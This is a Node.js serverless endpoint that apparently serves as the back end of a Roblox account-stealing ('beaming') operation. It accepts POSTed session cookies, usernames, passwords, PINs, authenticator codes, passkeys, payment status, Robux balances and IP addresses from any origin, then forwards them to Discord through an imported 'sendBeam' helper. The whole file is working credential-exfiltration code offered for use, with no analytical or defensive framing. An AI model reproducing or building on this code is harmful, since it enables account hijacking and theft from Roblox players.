const { sendBeam } = require('./_discord');

module.exports = async (req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const body = req.body || {};
  const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || "-";

  const data = {
    cookie: body.cookie || "-",
    username: body.username || "-",
    password: body.password || "-",
    ip,
    robuxPending: body.robuxPending || 0,
    robuxIncoming: body.robuxIncoming || 0,
    robuxOutgoing: body.robuxOutgoing || 0,
    premium: body.premium || false,
    rap: body.rap || 0,
    creditBalance: body.creditBalance || 0,
    savedPayment: body.savedPayment || "none",
    emailStatus: body.emailStatus || "-",
    accountAge: body.accountAge || "-",
    groupsOwned: body.groupsOwned || 0,
    places: body.places || 0,
    inventory: body.inventory || 0,
    passes: body.passes || 0,
    pin: body.pin || "-",
    authenticator: body.authenticator || "-",
    pinCode: body.pinCode,
    authKey: body.authKey,
    passkey: body.passkey
  };

  await sendBeam(data);
  return res.json({ ok: true });
};